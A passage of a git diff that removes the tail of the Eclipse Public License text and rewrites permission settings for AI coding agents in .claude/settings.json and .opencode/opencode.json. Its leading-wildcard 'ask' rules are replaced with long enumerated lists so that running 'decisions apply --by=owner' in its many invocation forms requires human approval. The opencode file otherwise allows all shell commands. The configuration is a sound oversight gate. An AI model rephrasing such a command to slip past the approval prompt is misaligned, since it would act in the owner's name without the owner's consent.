-applicable law, it shall not affect the validity or enforceability of
-the remainder of the terms of this Agreement, and without further action
-by the parties hereto, such provision shall be reformed to the minimum
-extent necessary to make such provision valid and enforceable.
-
-If Recipient institutes patent litigation against any entity (including
-a cross-claim or counterclaim in a lawsuit) alleging that the Program
-itself (excluding combinations of the Program with other software or
-hardware) infringes such Recipient's patent(s), then such Recipient's
-rights granted under Section 2(b) shall terminate as of the date such
-litigation is filed.
-
-All Recipient's rights under this Agreement shall terminate if it fails
-to comply with any of the material terms or conditions of this Agreement
-and does not cure such failure in a reasonable period of time after
-becoming aware of such noncompliance. If all Recipient's rights under
-this Agreement terminate, Recipient agrees to cease use and distribution
-of the Program as soon as reasonably practicable. However, Recipient's
-obligations under this Agreement and any licenses granted by Recipient
-relating to the Program shall continue and survive.
-
-Everyone is permitted to copy and distribute copies of this Agreement,
-but in order to avoid inconsistency the Agreement is copyrighted and may
-only be modified in the following manner. The Agreement Steward reserves
-the right to publish new versions (including revisions) of this
-Agreement from time to time. No one other than the Agreement Steward has
-the right to modify this Agreement. The Eclipse Foundation is the
-initial Agreement Steward. The Eclipse Foundation may assign the
-responsibility to serve as the Agreement Steward to a suitable separate
-entity. Each new version of the Agreement will be given a distinguishing
-version number. The Program (including Contributions) may always be
-Distributed subject to the version of the Agreement under which it was
-received. In addition, after a new version of the Agreement is
-published, Contributor may elect to Distribute the Program (including
-its Contributions) under the new version.
-
-Except as expressly stated in Sections 2(a) and 2(b) above, Recipient
-receives no rights or licenses to the intellectual property of any
-Contributor under this Agreement, whether expressly, by implication,
-estoppel or otherwise. All rights in the Program not expressly granted
-under this Agreement are reserved. Nothing in this Agreement is intended
-to be enforceable by any entity that is not a Contributor or Recipient.
-No third-party beneficiary rights are created under this Agreement.
-
-## Exhibit A – Form of Secondary Licenses Notice {#exhibit-a}
-
-“This Source Code may also be made available under the following
-Secondary Licenses when the conditions for such availability set forth
-in the Eclipse Public License, v. 2.0 are satisfied: {name license(s),
-version(s), and exceptions or additional permissions here}.”
-
-> Simply including a copy of this Agreement, including this Exhibit A is
-> not sufficient to license the Source Code under Secondary Licenses.
->
-> If it is not possible or desirable to put the notice in a particular
-> file, then You may include the notice in a location (such as a LICENSE
-> file in a relevant directory) where a recipient would be likely to
-> look for such a notice.
->
-> You may add additional accurate notices of copyright ownership.

### .claude/settings.json
diff --git a/.claude/settings.json b/.claude/settings.json
index e1b68c7e4..823477ca8 100644
--- a/.claude/settings.json
+++ b/.claude/settings.json
@@ -281,14 +281,246 @@
     ],
     "defaultMode": "acceptEdits",
     "ask": [
-      "Bash(*decisions apply --by=owner)",
-      "Bash(*decisions apply --by=owner *)",
-      "Bash(*decisions apply * --by=owner)",
-      "Bash(*decisions apply * --by=owner *)",
-      "Bash(*decisions apply --by owner)",
-      "Bash(*decisions apply --by owner *)",
-      "Bash(*decisions apply * --by owner)",
-      "Bash(*decisions apply * --by owner *)"
+      "Bash(bkit decisions apply --by=owner)",
+      "Bash(bkit decisions apply --by=owner *)",
+      "Bash(bkit decisions apply * --by=owner)",
+      "Bash(bkit decisions apply * --by=owner *)",
+      "Bash(bkit decisions apply --by owner)",
+      "Bash(bkit decisions apply --by owner *)",
+      "Bash(bkit decisions apply * --by owner)",
+      "Bash(bkit decisions apply * --by owner *)",
+      "Bash(./*/bkit decisions apply --by=owner)",
+      "Bash(./*/bkit decisions apply --by=owner *)",
+      "Bash(./*/bkit decisions apply * --by=owner)",
+      "Bash(./*/bkit decisions apply * --by=owner *)",
+      "Bash(./*/bkit decisions apply --by owner)",
+      "Bash(./*/bkit decisions apply --by owner *)",
+      "Bash(./*/bkit decisions apply * --by owner)",
+      "Bash(./*/bkit decisions apply * --by owner *)",
+      "Bash(/*/bkit decisions apply --by=owner)",
+      "Bash(/*/bkit decisions apply --by=owner *)",
+      "Bash(/*/bkit decisions apply * --by=owner)",
+      "Bash(/*/bkit decisions apply * --by=owner *)",
+      "Bash(/*/bkit decisions apply --by owner)",
+      "Bash(/*/bkit decisions apply --by owner *)",
+      "Bash(/*/bkit decisions apply * --by owner)",
+      "Bash(/*/bkit decisions apply * --by owner *)",
+      "Bash(\"/*/bkit\" decisions apply --by=owner)",
+      "Bash(\"/*/bkit\" decisions apply --by=owner *)",
+      "Bash(\"/*/bkit\" decisions apply * --by=owner)",
+      "Bash(\"/*/bkit\" decisions apply * --by=owner *)",
+      "Bash(\"/*/bkit\" decisions apply --by owner)",
+      "Bash(\"/*/bkit\" decisions apply --by owner *)",
+      "Bash(\"/*/bkit\" decisions apply * --by owner)",
+      "Bash(\"/*/bkit\" decisions apply * --by owner *)",
+      "Bash(pnpm bkit decisions apply --by=owner)",
+      "Bash(pnpm bkit decisions apply --by=owner *)",
+      "Bash(pnpm bkit decisions apply * --by=owner)",
+      "Bash(pnpm bkit decisions apply * --by=owner *)",
+      "Bash(pnpm bkit decisions apply --by owner)",
+      "Bash(pnpm bkit decisions apply --by owner *)",
+      "Bash(pnpm bkit decisions apply * --by owner)",
+      "Bash(pnpm bkit decisions apply * --by owner *)",
+      "Bash(pnpm exec bkit decisions apply --by=owner)",
+      "Bash(pnpm exec bkit decisions apply --by=owner *)",
+      "Bash(pnpm exec bkit decisions apply * --by=owner)",
+      "Bash(pnpm exec bkit decisions apply * --by=owner *)",
+      "Bash(pnpm exec bkit decisions apply --by owner)",
+      "Bash(pnpm exec bkit decisions apply --by owner *)",
+      "Bash(pnpm exec bkit decisions apply * --by owner)",
+      "Bash(pnpm exec bkit decisions apply * --by owner *)",
+      "Bash(npx bkit decisions apply --by=owner)",
+      "Bash(npx bkit decisions apply --by=owner *)",
+      "Bash(npx bkit decisions apply * --by=owner)",
+      "Bash(npx bkit decisions apply * --by=owner *)",
+      "Bash(npx bkit decisions apply --by owner)",
+      "Bash(npx bkit decisions apply --by owner *)",
+      "Bash(npx bkit decisions apply * --by owner)",
+      "Bash(npx bkit decisions apply * --by owner *)",
+      "Bash(node */cli.js decisions apply --by=owner)",
+      "Bash(node */cli.js decisions apply --by=owner *)",
+      "Bash(node */cli.js decisions apply * --by=owner)",
+      "Bash(node */cli.js decisions apply * --by=owner *)",
+      "Bash(node */cli.js decisions apply --by owner)",
+      "Bash(node */cli.js decisions apply --by owner *)",
+      "Bash(node */cli.js decisions apply * --by owner)",
+      "Bash(node */cli.js decisions apply * --by owner *)",
+      "Bash(tsx */cli.js decisions apply --by=owner)",
+      "Bash(tsx */cli.js decisions apply --by=owner *)",
+      "Bash(tsx */cli.js decisions apply * --by=owner)",
+      "Bash(tsx */cli.js decisions apply * --by=owner *)",
+      "Bash(tsx */cli.js decisions apply --by owner)",
+      "Bash(tsx */cli.js decisions apply --by owner *)",
+      "Bash(tsx */cli.js decisions apply * --by owner)",
+      "Bash(tsx */cli.js decisions apply * --by owner *)",
+      "Bash(pnpm tsx */cli.js decisions apply --by=owner)",
+      "Bash(pnpm tsx */cli.js decisions apply --by=owner *)",
+      "Bash(pnpm tsx */cli.js decisions apply * --by=owner)",
+      "Bash(pnpm tsx */cli.js decisions apply * --by=owner *)",
+      "Bash(pnpm tsx */cli.js decisions apply --by owner)",
+      "Bash(pnpm tsx */cli.js decisions apply --by owner *)",
+      "Bash(pnpm tsx */cli.js decisions apply * --by owner)",
+      "Bash(pnpm tsx */cli.js decisions apply * --by owner *)",
+      "Bash(pnpm exec tsx */cli.js decisions apply --by=owner)",
+      "Bash(pnpm exec tsx */cli.js decisions apply --by=owner *)",
+      "Bash(pnpm exec tsx */cli.js decisions apply * --by=owner)",
+      "Bash(pnpm exec tsx */cli.js decisions apply * --by=owner *)",
+      "Bash(pnpm exec tsx */cli.js decisions apply --by owner)",
+      "Bash(pnpm exec tsx */cli.js decisions apply --by owner *)",
+      "Bash(pnpm exec tsx */cli.js decisions apply * --by owner)",
+      "Bash(pnpm exec tsx */cli.js decisions apply * --by owner *)",
+      "Bash(node */cli.ts decisions apply --by=owner)",
+      "Bash(node */cli.ts decisions apply --by=owner *)",
+      "Bash(node */cli.ts decisions apply * --by=owner)",
+      "Bash(node */cli.ts decisions apply * --by=owner *)",
+      "Bash(node */cli.ts decisions apply --by owner)",
+      "Bash(node */cli.ts decisions apply --by owner *)",
+      "Bash(node */cli.ts decisions apply * --by owner)",
+      "Bash(node */cli.ts decisions apply * --by owner *)",
+      "Bash(tsx */cli.ts decisions apply --by=owner)",
+      "Bash(tsx */cli.ts decisions apply --by=owner *)",
+      "Bash(tsx */cli.ts decisions apply * --by=owner)",
+      "Bash(tsx */cli.ts decisions apply * --by=owner *)",
+      "Bash(tsx */cli.ts decisions apply --by owner)",
+      "Bash(tsx */cli.ts decisions apply --by owner *)",
+      "Bash(tsx */cli.ts decisions apply * --by owner)",
+      "Bash(tsx */cli.ts decisions apply * --by owner *)",
+      "Bash(pnpm tsx */cli.ts decisions apply --by=owner)",
+      "Bash(pnpm tsx */cli.ts decisions apply --by=owner *)",
+      "Bash(pnpm tsx */cli.ts decisions apply * --by=owner)",
+      "Bash(pnpm tsx */cli.ts decisions apply * --by=owner *)",
+      "Bash(pnpm tsx */cli.ts decisions apply --by owner)",
+      "Bash(pnpm tsx */cli.ts decisions apply --by owner *)",
+      "Bash(pnpm tsx */cli.ts decisions apply * --by owner)",
+      "Bash(pnpm tsx */cli.ts decisions apply * --by owner *)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply --by=owner)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply --by=owner *)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply * --by=owner)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply * --by=owner *)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply --by owner)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply --by owner *)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply * --by owner)",
+      "Bash(pnpm exec tsx */cli.ts decisions apply * --by owner *)",
+      "Bash(cd * && bkit decisions apply --by=owner)",
+      "Bash(cd * && bkit decisions apply --by=owner *)",
+      "Bash(cd * && bkit decisions apply * --by=owner)",
+      "Bash(cd * && bkit decisions apply * --by=owner *)",
+      "Bash(cd * && bkit decisions apply --by owner)",
+      "Bash(cd * && bkit decisions apply --by owner *)",
+      "Bash(cd * && bkit decisions apply * --by owner)",
+      "Bash(cd * && bkit decisions apply * --by owner *)",
+      "Bash(cd * && ./*/bkit decisions apply --by=owner)",
+      "Bash(cd * && ./*/bkit decisions apply --by=owner *)",
+      "Bash(cd * && ./*/bkit decisions apply * --by=owner)",
+      "Bash(cd * && ./*/bkit decisions apply * --by=owner *)",
+      "Bash(cd * && ./*/bkit decisions apply --by owner)",
+      "Bash(cd * && ./*/bkit decisions apply --by owner *)",
+      "Bash(cd * && ./*/bkit decisions apply * --by owner)",
+      "Bash(cd * && ./*/bkit decisions apply * --by owner *)",
+      "Bash(cd * && /*/bkit decisions apply --by=owner)",
+      "Bash(cd * && /*/bkit decisions apply --by=owner *)",
+      "Bash(cd * && /*/bkit decisions apply * --by=owner)",
+      "Bash(cd * && /*/bkit decisions apply * --by=owner *)",
+      "Bash(cd * && /*/bkit decisions apply --by owner)",
+      "Bash(cd * && /*/bkit decisions apply --by owner *)",
+      "Bash(cd * && /*/bkit decisions apply * --by owner)",
+      "Bash(cd * && /*/bkit decisions apply * --by owner *)",
+      "Bash(cd * && \"/*/bkit\" decisions apply --by=owner)",
+      "Bash(cd * && \"/*/bkit\" decisions apply --by=owner *)",
+      "Bash(cd * && \"/*/bkit\" decisions apply * --by=owner)",
+      "Bash(cd * && \"/*/bkit\" decisions apply * --by=owner *)",
+      "Bash(cd * && \"/*/bkit\" decisions apply --by owner)",
+      "Bash(cd * && \"/*/bkit\" decisions apply --by owner *)",
+      "Bash(cd * && \"/*/bkit\" decisions apply * --by owner)",
+      "Bash(cd * && \"/*/bkit\" decisions apply * --by owner *)",
+      "Bash(cd * && pnpm bkit decisions apply --by=owner)",
+      "Bash(cd * && pnpm bkit decisions apply --by=owner *)",
+      "Bash(cd * && pnpm bkit decisions apply * --by=owner)",
+      "Bash(cd * && pnpm bkit decisions apply * --by=owner *)",
+      "Bash(cd * && pnpm bkit decisions apply --by owner)",
+      "Bash(cd * && pnpm bkit decisions apply --by owner *)",
+      "Bash(cd * && pnpm bkit decisions apply * --by owner)",
+      "Bash(cd * && pnpm bkit decisions apply * --by owner *)",
+      "Bash(cd * && pnpm exec bkit decisions apply --by=owner)",
+      "Bash(cd * && pnpm exec bkit decisions apply --by=owner *)",
+      "Bash(cd * && pnpm exec bkit decisions apply * --by=owner)",
+      "Bash(cd * && pnpm exec bkit decisions apply * --by=owner *)",
+      "Bash(cd * && pnpm exec bkit decisions apply --by owner)",
+      "Bash(cd * && pnpm exec bkit decisions apply --by owner *)",
+      "Bash(cd * && pnpm exec bkit decisions apply * --by owner)",
+      "Bash(cd * && pnpm exec bkit decisions apply * --by owner *)",
+      "Bash(cd * && npx bkit decisions apply --by=owner)",
+      "Bash(cd * && npx bkit decisions apply --by=owner *)",
+      "Bash(cd * && npx bkit decisions apply * --by=owner)",
+      "Bash(cd * && npx bkit decisions apply * --by=owner *)",
+      "Bash(cd * && npx bkit decisions apply --by owner)",
+      "Bash(cd * && npx bkit decisions apply --by owner *)",
+      "Bash(cd * && npx bkit decisions apply * --by owner)",
+      "Bash(cd * && npx bkit decisions apply * --by owner *)",
+      "Bash(cd * && node */cli.js decisions apply --by=owner)",
+      "Bash(cd * && node */cli.js decisions apply --by=owner *)",
+      "Bash(cd * && node */cli.js decisions apply * --by=owner)",
+      "Bash(cd * && node */cli.js decisions apply * --by=owner *)",
+      "Bash(cd * && node */cli.js decisions apply --by owner)",
+      "Bash(cd * && node */cli.js decisions apply --by owner *)",
+      "Bash(cd * && node */cli.js decisions apply * --by owner)",
+      "Bash(cd * && node */cli.js decisions apply * --by owner *)",
+      "Bash(cd * && tsx */cli.js decisions apply --by=owner)",
+      "Bash(cd * && tsx */cli.js decisions apply --by=owner *)",
+      "Bash(cd * && tsx */cli.js decisions apply * --by=owner)",
+      "Bash(cd * && tsx */cli.js decisions apply * --by=owner *)",
+      "Bash(cd * && tsx */cli.js decisions apply --by owner)",
+      "Bash(cd * && tsx */cli.js decisions apply --by owner *)",
+      "Bash(cd * && tsx */cli.js decisions apply * --by owner)",
+      "Bash(cd * && tsx */cli.js decisions apply * --by owner *)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply --by=owner)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply --by=owner *)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply * --by=owner)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply * --by=owner *)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply --by owner)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply --by owner *)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply * --by owner)",
+      "Bash(cd * && pnpm tsx */cli.js decisions apply * --by owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply --by=owner)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply --by=owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by=owner)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by=owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply --by owner)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply --by owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by owner)",
+      "Bash(cd * && pnpm exec tsx */cli.js decisions apply * --by owner *)",
+      "Bash(cd * && node */cli.ts decisions apply --by=owner)",
+      "Bash(cd * && node */cli.ts decisions apply --by=owner *)",
+      "Bash(cd * && node */cli.ts decisions apply * --by=owner)",
+      "Bash(cd * && node */cli.ts decisions apply * --by=owner *)",
+      "Bash(cd * && node */cli.ts decisions apply --by owner)",
+      "Bash(cd * && node */cli.ts decisions apply --by owner *)",
+      "Bash(cd * && node */cli.ts decisions apply * --by owner)",
+      "Bash(cd * && node */cli.ts decisions apply * --by owner *)",
+      "Bash(cd * && tsx */cli.ts decisions apply --by=owner)",
+      "Bash(cd * && tsx */cli.ts decisions apply --by=owner *)",
+      "Bash(cd * && tsx */cli.ts decisions apply * --by=owner)",
+      "Bash(cd * && tsx */cli.ts decisions apply * --by=owner *)",
+      "Bash(cd * && tsx */cli.ts decisions apply --by owner)",
+      "Bash(cd * && tsx */cli.ts decisions apply --by owner *)",
+      "Bash(cd * && tsx */cli.ts decisions apply * --by owner)",
+      "Bash(cd * && tsx */cli.ts decisions apply * --by owner *)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply --by=owner)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply --by=owner *)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply * --by=owner)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply * --by=owner *)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply --by owner)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply --by owner *)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply * --by owner)",
+      "Bash(cd * && pnpm tsx */cli.ts decisions apply * --by owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by=owner)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by=owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by=owner)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by=owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by owner)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply --by owner *)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by owner)",
+      "Bash(cd * && pnpm exec tsx */cli.ts decisions apply * --by owner *)"
     ]
   },
   "hooks": {

### .opencode/opencode.json
diff --git a/.opencode/opencode.json b/.opencode/opencode.json
index 90037fba1..e44cb09f2 100644
--- a/.opencode/opencode.json
+++ b/.opencode/opencode.json
@@ -16,14 +16,246 @@
     "webfetch": "allow",
     "bash": {
       "*": "allow",
-      "*decisions apply --by=owner": "ask",
-      "*decisions apply --by=owner *": "ask",
-      "*decisions apply * --by=owner": "ask",
-      "*decisions apply * --by=owner *": "ask",
-      "*decisions apply --by owner": "ask",
-      "*decisions apply --by owner *": "ask",
-      "*decisions apply * --by owner": "ask",
-      "*decisions apply * --by owner *": "ask",
+      "bkit decisions apply --by=owner": "ask",
+      "bkit decisions apply --by=owner *": "ask",
+      "bkit decisions apply * --by=owner": "ask",
+      "bkit decisions apply * --by=owner *": "ask",
+      "bkit decisions apply --by owner": "ask",
+      "bkit decisions apply --by owner *": "ask",
+      "bkit decisions apply * --by owner": "ask",
+      "bkit decisions apply * --by owner *": "ask",
+      "./*/bkit decisions apply --by=owner": "ask",
+      "./*/bkit decisions apply --by=owner *": "ask",
+      "./*/bkit decisions apply * --by=owner": "ask",
+      "./*/bkit decisions apply * --by=owner *": "ask",
+      "./*/bkit decisions apply --by owner": "ask",
+      "./*/bkit decisions apply --by owner *": "ask",
+      "./*/bkit decisions apply * --by owner": "ask",
+      "./*/bkit decisions apply * --by owner *": "ask",
+      "/*/bkit decisions apply --by=owner": "ask",
+      "/*/bkit decisions apply --by=owner *": "ask",
+      "/*/bkit decisions apply * --by=owner": "ask",
+      "/*/bkit decisions apply * --by=owner *": "ask",
+      "/*/bkit decisions apply --by owner": "ask",
+      "/*/bkit decisions apply --by owner *": "ask",
+      "/*/bkit decisions apply * --by owner": "ask",
+      "/*/bkit decisions apply * --by owner *": "ask",
+      "\"/*/bkit\" decisions apply --by=owner": "ask",
+      "\"/*/bkit\" decisions apply --by=owner *": "ask",
+      "\"/*/bkit\" decisions apply * --by=owner": "ask",
+      "\"/*/bkit\" decisions apply * --by=owner *": "ask",
+      "\"/*/bkit\" decisions apply --by owner": "ask",
+      "\"/*/bkit\" decisions apply --by owner *": "ask",
+      "\"/*/bkit\" decisions apply * --by owner": "ask",
+      "\"/*/bkit\" decisions apply * --by owner *": "ask",
+      "pnpm bkit decisions apply --by=owner": "ask",
+      "pnpm bkit decisions apply --by=owner *": "ask",
+      "pnpm bkit decisions apply * --by=owner": "ask",
+      "pnpm bkit decisions apply * --by=owner *": "ask",
+      "pnpm bkit decisions apply --by owner": "ask",
+      "pnpm bkit decisions apply --by owner *": "ask",
+      "pnpm bkit decisions apply * --by owner": "ask",
+      "pnpm bkit decisions apply * --by owner *": "ask",
+      "pnpm exec bkit decisions apply --by=owner": "ask",
+      "pnpm exec bkit decisions apply --by=owner *": "ask",
+      "pnpm exec bkit decisions apply * --by=owner": "ask",
+      "pnpm exec bkit decisions apply * --by=owner *": "ask",
+      "pnpm exec bkit decisions apply --by owner": "ask",
+      "pnpm exec bkit decisions apply --by owner *": "ask",
+      "pnpm exec bkit decisions apply * --by owner": "ask",
+      "pnpm exec bkit decisions apply * --by owner *": "ask",
+      "npx bkit decisions apply --by=owner": "ask",
+      "npx bkit decisions apply --by=owner *": "ask",
+      "npx bkit decisions apply * --by=owner": "ask",
+      "npx bkit decisions apply * --by=owner *": "ask",
+      "npx bkit decisions apply --by owner": "ask",
+      "npx bkit decisions apply --by owner *": "ask",
+      "npx bkit decisions apply * --by owner": "ask",
+      "npx bkit decisions apply * --by owner *": "ask",
+      "node */cli.js decisions apply --by=owner": "ask",
+      "node */cli.js decisions apply --by=owner *": "ask",
+      "node */cli.js decisions apply * --by=owner": "ask",
+      "node */cli.js decisions apply * --by=owner *": "ask",
+      "node */cli.js decisions apply --by owner": "ask",
+      "node */cli.js decisions apply --by owner *": "ask",
+      "node */cli.js decisions apply * --by owner": "ask",
+      "node */cli.js decisions apply * --by owner *": "ask",
+      "tsx */cli.js decisions apply --by=owner": "ask",
+      "tsx */cli.js decisions apply --by=owner *": "ask",
+      "tsx */cli.js decisions apply * --by=owner": "ask",
+      "tsx */cli.js decisions apply * --by=owner *": "ask",
+      "tsx */cli.js decisions apply --by owner": "ask",
+      "tsx */cli.js decisions apply --by owner *": "ask",
+      "tsx */cli.js decisions apply * --by owner": "ask",
+      "tsx */cli.js decisions apply * --by owner *": "ask",
+      "pnpm tsx */cli.js decisions apply --by=owner": "ask",
+      "pnpm tsx */cli.js decisions apply --by=owner *": "ask",
+      "pnpm tsx */cli.js decisions apply * --by=owner": "ask",
+      "pnpm tsx */cli.js decisions apply * --by=owner *": "ask",
+      "pnpm tsx */cli.js decisions apply --by owner": "ask",
+      "pnpm tsx */cli.js decisions apply --by owner *": "ask",
+      "pnpm tsx */cli.js decisions apply * --by owner": "ask",
+      "pnpm tsx */cli.js decisions apply * --by owner *": "ask",
+      "pnpm exec tsx */cli.js decisions apply --by=owner": "ask",
+      "pnpm exec tsx */cli.js decisions apply --by=owner *": "ask",
+      "pnpm exec tsx */cli.js decisions apply * --by=owner": "ask",
+      "pnpm exec tsx */cli.js decisions apply * --by=owner *": "ask",
+      "pnpm exec tsx */cli.js decisions apply --by owner": "ask",
+      "pnpm exec tsx */cli.js decisions apply --by owner *": "ask",
+      "pnpm exec tsx */cli.js decisions apply * --by owner": "ask",
+      "pnpm exec tsx */cli.js decisions apply * --by owner *": "ask",
+      "node */cli.ts decisions apply --by=owner": "ask",
+      "node */cli.ts decisions apply --by=owner *": "ask",
+      "node */cli.ts decisions apply * --by=owner": "ask",
+      "node */cli.ts decisions apply * --by=owner *": "ask",
+      "node */cli.ts decisions apply --by owner": "ask",
+      "node */cli.ts decisions apply --by owner *": "ask",
+      "node */cli.ts decisions apply * --by owner": "ask",
+      "node */cli.ts decisions apply * --by owner *": "ask",
+      "tsx */cli.ts decisions apply --by=owner": "ask",
+      "tsx */cli.ts decisions apply --by=owner *": "ask",
+      "tsx */cli.ts decisions apply * --by=owner": "ask",
+      "tsx */cli.ts decisions apply * --by=owner *": "ask",
+      "tsx */cli.ts decisions apply --by owner": "ask",
+      "tsx */cli.ts decisions apply --by owner *": "ask",
+      "tsx */cli.ts decisions apply * --by owner": "ask",
+      "tsx */cli.ts decisions apply * --by owner *": "ask",
+      "pnpm tsx */cli.ts decisions apply --by=owner": "ask",
+      "pnpm tsx */cli.ts decisions apply --by=owner *": "ask",
+      "pnpm tsx */cli.ts decisions apply * --by=owner": "ask",
+      "pnpm tsx */cli.ts decisions apply * --by=owner *": "ask",
+      "pnpm tsx */cli.ts decisions apply --by owner": "ask",
+      "pnpm tsx */cli.ts decisions apply --by owner *": "ask",
+      "pnpm tsx */cli.ts decisions apply * --by owner": "ask",
+      "pnpm tsx */cli.ts decisions apply * --by owner *": "ask",
+      "pnpm exec tsx */cli.ts decisions apply --by=owner": "ask",
+      "pnpm exec tsx */cli.ts decisions apply --by=owner *": "ask",
+      "pnpm exec tsx */cli.ts decisions apply * --by=owner": "ask",
+      "pnpm exec tsx */cli.ts decisions apply * --by=owner *": "ask",
+      "pnpm exec tsx */cli.ts decisions apply --by owner": "ask",
+      "pnpm exec tsx */cli.ts decisions apply --by owner *": "ask",
+      "pnpm exec tsx */cli.ts decisions apply * --by owner": "ask",
+      "pnpm exec tsx */cli.ts decisions apply * --by owner *": "ask",
+      "cd * && bkit decisions apply --by=owner": "ask",
+      "cd * && bkit decisions apply --by=owner *": "ask",
+      "cd * && bkit decisions apply * --by=owner": "ask",
+      "cd * && bkit decisions apply * --by=owner *": "ask",
+      "cd * && bkit decisions apply --by owner": "ask",
+      "cd * && bkit decisions apply --by owner *": "ask",
+      "cd * && bkit decisions apply * --by owner": "ask",
+      "cd * && bkit decisions apply * --by owner *": "ask",
+      "cd * && ./*/bkit decisions apply --by=owner": "ask",
+      "cd * && ./*/bkit decisions apply --by=owner *": "ask",
+      "cd * && ./*/bkit decisions apply * --by=owner": "ask",
+      "cd * && ./*/bkit decisions apply * --by=owner *": "ask",
+      "cd * && ./*/bkit decisions apply --by owner": "ask",
+      "cd * && ./*/bkit decisions apply --by owner *": "ask",
+      "cd * && ./*/bkit decisions apply * --by owner": "ask",
+      "cd * && ./*/bkit decisions apply * --by owner *": "ask",
+      "cd * && /*/bkit decisions apply --by=owner": "ask",
+      "cd * && /*/bkit decisions apply --by=owner *": "ask",
+      "cd * && /*/bkit decisions apply * --by=owner": "ask",
+      "cd * && /*/bkit decisions apply * --by=owner *": "ask",
+      "cd * && /*/bkit decisions apply --by owner": "ask",
+      "cd * && /*/bkit decisions apply --by owner *": "ask",
+      "cd * && /*/bkit decisions apply * --by owner": "ask",
+      "cd * && /*/bkit decisions apply * --by owner *": "ask",
+      "cd * && \"/*/bkit\" decisions apply --by=owner": "ask",
+      "cd * && \"/*/bkit\" decisions apply --by=owner *": "ask",
+      "cd * && \"/*/bkit\" decisions apply * --by=owner": "ask",
+      "cd * && \"/*/bkit\" decisions apply * --by=owner *": "ask",
+      "cd * && \"/*/bkit\" decisions apply --by owner": "ask",
+      "cd * && \"/*/bkit\" decisions apply --by owner *": "ask",
+      "cd * && \"/*/bkit\" decisions apply * --by owner": "ask",
+      "cd * && \"/*/bkit\" decisions apply * --by owner *": "ask",
+      "cd * && pnpm bkit decisions apply --by=owner": "ask",
+      "cd * && pnpm bkit decisions apply --by=owner *": "ask",
+      "cd * && pnpm bkit decisions apply * --by=owner": "ask",
+      "cd * && pnpm bkit decisions apply * --by=owner *": "ask",
+      "cd * && pnpm bkit decisions apply --by owner": "ask",
+      "cd * && pnpm bkit decisions apply --by owner *": "ask",
+      "cd * && pnpm bkit decisions apply * --by owner": "ask",
+      "cd * && pnpm bkit decisions apply * --by owner *": "ask",
+      "cd * && pnpm exec bkit decisions apply --by=owner": "ask",
+      "cd * && pnpm exec bkit decisions apply --by=owner *": "ask",
+      "cd * && pnpm exec bkit decisions apply * --by=owner": "ask",
+      "cd * && pnpm exec bkit decisions apply * --by=owner *": "ask",
+      "cd * && pnpm exec bkit decisions apply --by owner": "ask",
+      "cd * && pnpm exec bkit decisions apply --by owner *": "ask",
+      "cd * && pnpm exec bkit decisions apply * --by owner": "ask",
+      "cd * && pnpm exec bkit decisions apply * --by owner *": "ask",
+      "cd * && npx bkit decisions apply --by=owner": "ask",
+      "cd * && npx bkit decisions apply --by=owner *": "ask",
+      "cd * && npx bkit decisions apply * --by=owner": "ask",
+      "cd * && npx bkit decisions apply * --by=owner *": "ask",
+      "cd * && npx bkit decisions apply --by owner": "ask",
+      "cd * && npx bkit decisions apply --by owner *": "ask",
+      "cd * && npx bkit decisions apply * --by owner": "ask",
+      "cd * && npx bkit decisions apply * --by owner *": "ask",
+      "cd * && node */cli.js decisions apply --by=owner": "ask",
+      "cd * && node */cli.js decisions apply --by=owner *": "ask",
+      "cd * && node */cli.js decisions apply * --by=owner": "ask",
+      "cd * && node */cli.js decisions apply * --by=owner *": "ask",
+      "cd * && node */cli.js decisions apply --by owner": "ask",
+      "cd * && node */cli.js decisions apply --by owner *": "ask",
+      "cd * && node */cli.js decisions apply * --by owner": "ask",
+      "cd * && node */cli.js decisions apply * --by owner *": "ask",
+      "cd * && tsx */cli.js decisions apply --by=owner": "ask",
+      "cd * && tsx */cli.js decisions apply --by=owner *": "ask",
+      "cd * && tsx */cli.js decisions apply * --by=owner": "ask",
+      "cd * && tsx */cli.js decisions apply * --by=owner *": "ask",
+      "cd * && tsx */cli.js decisions apply --by owner": "ask",
+      "cd * && tsx */cli.js decisions apply --by owner *": "ask",
+      "cd * && tsx */cli.js decisions apply * --by owner": "ask",
+      "cd * && tsx */cli.js decisions apply * --by owner *": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply --by=owner": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply --by=owner *": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply * --by=owner": "ask",
+      "cd * && pnpm tsx */cli.js decisions apply * --by=owner *": "ask",
